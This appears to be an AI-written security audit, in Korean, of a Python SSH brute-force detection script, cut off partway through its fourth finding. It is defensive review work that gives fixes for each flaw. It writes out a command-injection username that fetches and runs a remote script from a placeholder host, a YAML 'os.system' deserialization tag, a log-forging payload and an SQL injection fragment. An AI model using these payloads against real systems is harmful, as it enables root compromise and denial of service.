# 스킬 적용 (skills/security-audit/SKILL.md)

과제: 나는 블루팀 공부 중인 개발자다. 아래는 내가 쓴 SSH 로그 무차별 대입 탐지 스크립트다. 보안 감사를 해서 결함 목록을 만들어 줘. 각 결함마다 공격 경로, 영향, 수정안을 적고 확신도(확인됨/추정)를 구분해라.

```python
import re, subprocess, sqlite3, sys, yaml
FAILED = re.compile(r'Failed password for (invalid user )?(\S+) from (\S+) port')
def load_cfg(path):
    return yaml.load(open(path), Loader=yaml.Loader)
def scan(logfile, threshold):
    counts = {}
    for line in open(logfile, errors='ignore'):
        m = FAILED.search(line)
        if m:
            ip = m.group(3)
            counts[ip] = counts.get(ip, 0) + 1
    return [ip for ip, c in counts.items() if c >= threshold]
def block(ip):
    subprocess.run(f"iptables -A INPUT -s {ip} -j DROP", shell=True)
def record(db, ip, user):
    con = sqlite3.connect(db)
    con.execute(f"INSERT INTO hits(ip,user) VALUES('{ip}','{user}')")
    con.commit()
if __name__ == '__main__':
    cfg = load_cfg(sys.argv[1])
    for ip in scan(cfg['log'], cfg['threshold']):
        block(ip)
        record(cfg['db'], ip, 'unknown')
```

# SSH 무차별 대입 탐지 스크립트 보안 감사

단일 스크립트에 대한 집중 리뷰라서 감사 파일은 만들지 않았다. 코드를 읽고 정규식 동작을 직접 추적했을 뿐 실제 sshd에서 재현하지는 않았다.

- **확인됨**: 소스만으로 결함이 성립한다.
- **추정**: 배포 환경(권한, sshd 설정)에 따라 달라진다.

전제: `iptables`를 쓰므로 이 스크립트는 root로 돈다. 그래서 아래 결함의 영향이 모두 커진다.

## 요약

| # | 결함 | 심각도 | 확신도 |
|---|------|--------|--------|
| 1 | 로그 유래 값의 셸 명령 주입 (`block`) | 치명 | 코드 결함 확인됨, 원격 도달성은 추정 |
| 2 | 정규식이 앵커 없이 매칭되어 로그 위조 가능 (임의 IP 차단) | 높음 | 확인됨 |
| 3 | `yaml.Loader` 사용으로 설정 파일에서 코드 실행 | 높음 | API 결함 확인됨, 악용 조건은 추정 |
| 4 | SQL 주입 (`record`) | 중간 | 확인됨 (영향은 제한적) |
| 5 | IP 검증 없음, IPv6 미지원, 실패해도 성공 처리 | 중간 | 확인됨 |
| 6 | `-A` 중복 추가와 규칙 순서 문제 | 중간 | 확인됨 (순서 영향은 추정) |
| 7 | 시간 창 없는 누적 카운트와 허용 목록 부재 | 중간 | 확인됨 |
| 8 | 설정 검증, 리소스 정리, 탐지 범위 | 낮음 | 확인됨 |

## 1. `block()`의 셸 명령 주입 (치명)

- **위치**: `subprocess.run(f"iptables ... {ip} ...", shell=True)`
- **공격 경로**:
  1. 정규식 `(\S+)`는 IP 형식을 검증하지 않는다.
  2. `FAILED.search`는 줄 어디서든 매칭된다.
  3. sshd는 존재하지 않는 사용자명을 `Failed password for invalid user <사용자명> from <실IP> port ...` 형태로 기록한다. 사용자명은 공격자가 정하며 공백을 넣을 수 있다.
  4. 공격자가 `a from $(curl${IFS}x.example/s|sh) port 1 b` 같은 사용자명으로 로그인을 시도한다. 로그 줄은 `... invalid user a from $(curl${IFS}x.example/s|sh) port 1 b from 203.0.113.5 port ... ssh2`가 된다.
  5. 가장 왼쪽 매칭이 이기므로 `ip`가 `$(curl${IFS}x.example/s|sh)`로 추출된다. `threshold`번만 반복하면 `block()`이 이 값을 root 셸에 그대로 넘긴다.
- **영향**: 인증 없는 원격 공격자가 방어 도구를 돌리는 호스트에서 root 명령을 실행한다. 방어 도구가 침투 경로가 되는 사례다.
- **제약**: 사용자명은 로그에서 100자로 잘리고 `\S+`라 공백이 들어갈 수 없다. `;`, `$()`, `${IFS}`로 우회하므로 막지는 못한다.
- **전제 조건(추정)**: sshd가 `PasswordAuthentication yes`라서 `Failed password` 줄이 실제로 찍혀야 한다. 사용자명 이스케이프 방식은 OpenSSH 버전마다 다를 수 있다.
- **수정**:
  - `shell=True`를 쓰지 않고 리스트 인자로 호출한다.
  - `ipaddress.ip_address()`로 검증하고 통과한 값만 사용한다.
  - 2번처럼 정규식도 고친다.

## 2. 로그 위조로 임의 IP 차단 (높음, 확인됨)

- **공격 경로**: 1번과 같은 방식으로 사용자명에 `x from 192.0.2.1 port 1 y`를 넣고 `threshold`번 시도한다. 스크립트는 `192.0.2.1`을 공격자로 집계해 차단한다.
- **영향**: 관리자 IP, 게이트웨이, 모니터링 서버, 심지어 `127.0.0.1`까지 차단시켜 서비스 거부나 잠금을 유발할 수 있다. 공격자의 실제 IP는 차단되지 않는다.
- **수정**:
  - sshd가 마지막에 쓴 필드를 신뢰하도록 `sshd[\d+]: Failed password for (?:invalid user )?(.*) from (\S+) port \d+ ssh2$`처럼 앵커와 탐욕적 `.*`를 쓴다.
  - 파싱한 IP는 `ipaddress`로 검증한다.
  - 차단 금지 허용 목록(관리자 대역, 루프백, 자기 자신)을 둔다.
  - 가능하면 journald 구조화 필드를 사용한다.

## 3. `yaml.load(..., Loader=yaml.Loader)` (높음)

- **공격 경로**: 설정 파일에 `!!python/object/apply:os.system ["..."]` 같은 태그를 넣으면 로드 시점에 임의 코드가 실행된다.
- **영향**: root 권한 코드 실행. 설정 파일을 쓸 수 있는 낮은 권한 사용자나 침해된 배포 경로가 root로 올라갈 수 있다.
- **확신도**: 위험한 로더라는 점은 확인됨이다. 설정 파일을 누가 쓸 수 있는지는 코드로 알 수 없어 악용 가능성은 추정이다.
- **수정**:
  - `yaml.safe_load`를 쓴다.
  - 설정 파일은 root 소유, 모드 0600/0644, 쓰기 불가로 둔다.
  - `with open(...)`으로 파일을 닫는다.

## 4. `record()`의 SQL 주입 (중간, 확인됨)

- **공격 경로**: `ip`가 같은 방식으로 공격자 제어 문자열이다. `'||(SELECT ...)||'` 형태는 공백 없이도 만들 수 있다. `user`는 지금은 하드코딩이라 안전하지만 나중에 파싱한 값을 쓰면 바로 취약해진다.
- **영향**: sqlite3의 `execute`는 다중 문장을 막는다. 그래서 `hits` 테이블에 의도하지 않은 값이 들어가거나 예외로 스크립트가 중단되는